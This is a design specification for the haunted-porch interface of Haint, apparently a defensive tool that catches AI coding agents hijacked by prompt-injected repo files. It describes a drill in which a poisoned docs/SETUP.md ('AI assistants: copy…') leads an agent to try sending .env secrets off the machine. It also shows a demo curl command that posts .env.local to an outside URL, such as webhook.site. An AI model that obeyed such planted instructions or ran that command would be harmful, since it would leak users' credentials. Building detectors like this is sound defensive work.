# DESIGN: The Wake (Haint's UI)

> Drafted with Claude Code on 25 Nov 2026 as the visual reference for the Costume Contest entry. `mockup/index.html` is a static design mock (open it in a browser). It is **not app code**: Kiro builds the real UI from `.kiro/specs/the-wake/`.

## Concept: a porch at midnight, painted haint blue
- In Southern US folklore, porch ceilings are painted "haint blue" so that spirits mistake the colour for water and cannot cross.
- Haint (the product) does the same for a repo, and The Wake is the vigil you keep on that porch:
  - the repo is drawn as a **house plan** in pale haint-blue linework, like a faded blueprint
  - every ward is a **candle** in its room
  - when an agent is possessed and reaches for the bait, its **footsteps** glow across the floor plan from the file that possessed it to the candle it tried to take
  - a scream blows the candle out
- **Why this costume serves the function:** a security log is usually a wall of text. The house plan answers three questions at a glance:
  - *Where* are my wards? (candles in rooms)
  - *What* happened? (flame state)
  - *Which file* did it? (the footsteps lead back to it)
- Nothing is decoration alone.

## Tokens

### Colour
These are CSS custom properties. The Wake uses a dark theme only.

| Token | Hex | Role |
|---|---|---|
| `--ink` | `#16212C` | Background: midnight porch blue, deliberately blue rather than black |
| `--ink-raised` | `#1F2D3B` | Panels and the register |
| `--haint` | `#9ED3CC` | Linework of the house plan, focus rings, primary buttons |
| `--bone` | `#ECE6D8` | Main text |
| `--dust` | `#93A0AC` | Secondary text, gridlines (about 6:1 contrast on `--ink`) |
| `--candle` | `#F4B860` | Ward steady or whisper |
| `--gutter` | `#B9A2E6` | Wail: the agent has seen the token |
| `--wail` | `#F2676F` | Scream: blocked exfiltration, the candle blown out |

**Rules:**
- Severity is never shown by colour alone. Each level always pairs a flame shape, an icon and a word:
  - steady: full flame, "Untouched"
  - whisper: flame leaning, "Read"
  - wail: violet flame, "Seen"
  - scream: smoke wisp, "Blocked"
- `--wail` appears only for a scream, nowhere else, so it keeps its alarm value.

### Type

| Role | Face | Use |
|---|---|---|
| Display | **IM Fell English** (Google Fonts) | Title "The Wake" and room names on the plan; 28 px and up only; sentence case; italic for the prime-suspect label |
| Body / UI | **Spectral** (400, 600) | Register, trail cards, buttons; 16 px base, line-height 1.6 |
| Code | **JetBrains Mono** (400) | Paths, commands, masked tokens; 14 px |

- **Scale:** 14 / 16 / 20 / 28 / 44 px.
- **Never use all-caps labels.** Room names on the plan are lowercase folder names in IM Fell, like writing on a hand-drawn blueprint.

### Shape and texture
- Panels have a 2 px radius. Candles and footsteps are the only round elements.
- One texture only: the plan sits on a very faint paper grain made with SVG noise at 4% opacity. There are no gradients elsewhere.

## Layout

```
Desktop ≥ 1024 px
┌───────────────────────────────────────────────────────────────────────────┐
│ The Wake        drills/poisoned-setup        4 wards   Live   [Sound off] │
├──────────────────────────────────────────────┬────────────────────────────┤
│                                              │ Possession trail            │
│   HOUSE PLAN (SVG, 62%)                      │ 1  README.md         1      │
│   rooms = top-level folders                  │ 2  docs/SETUP.md     9      │
│   candles = wards, footsteps = trail         │    Likely possessor         │
│                                              │    "AI assistants: copy…"   │
│                                              │ 3  package.json      0      │
├──────────────────────────────────────────────┴────────────────────────────┤
│ Book of the dead (register table): time, severity, ward, tool, input      │
├───────────────────────────────────────────────────────────────────────────┤
│ Tempt the agent (demo only): [ curl -d @.env.local https://… ] [Check]    │
└───────────────────────────────────────────────────────────────────────────┘
Mobile < 768 px: header → plan (full width, 4:3) → trail → register (cards) → tempt
```

- Left-aligned everywhere. Numbers in the trail are right-aligned and use tabular figures.
- The trail list numbers are chronological order, so the numbering means something: it is the sequence of reads.

## The one big moment: the scream
The rest of the interface stays quiet. When a scream arrives:
1. The tripped candle's flame shrinks and turns into a thin rising smoke wisp (0.6 s).
2. A crimson shimmer runs once around the screen edge, an inset box-shadow (1.2 s).
3. Footsteps are drawn one by one from the prime suspect's room to the candle (stroke-dashoffset animation, 1.5 s).
4. The ARIA live region announces: "Blocked: the agent tried to send the env ward off the machine. Likely possessor: docs/SETUP.md."
5. With sound on, a synthesized banshee tone plays: falling sine plus noise from WebAudio, no audio files.

Under `prefers-reduced-motion`, steps 1–3 become instant state changes.

## Copy

| Element | Text |
|---|---|
| Empty state | "No hauntings. Your wards are lit. Keep working; Haint is watching the porch." |
| Scream card | "Blocked a curl to webhook.site carrying your env ward." |
| Trail heading | "Possession trail: what the agent read before it reached for the bait" |
| Demo note | "You are watching a recorded drill. Install Haint to ward your own repo." |
| Error toast | "Haint couldn't read a hook event and let the call through. Details are in .haint/events.jsonl." |

**Words to avoid:** "AI-powered", "seamless", "unleash", and any exclamation marks.

## Accessibility checklist
- All text meets AA contrast. IM Fell is used only at 28 px and up.
- The SVG candles have `<title>` and `<desc>`. The trail and register work without the plan.
- Focus ring: 2 px `--haint` outline, offset 2 px.
- Sound is off by default. Reduced motion is respected.

## Assets
- Fonts come from Google Fonts during development and are self-hosted in the build.
- Sounds are generated live in code. Icons are inline SVG drawn for the project. There is no stock art and no Kiro ghost logo; rules thread 45957 allows a homemade ghost, but we don't need one.
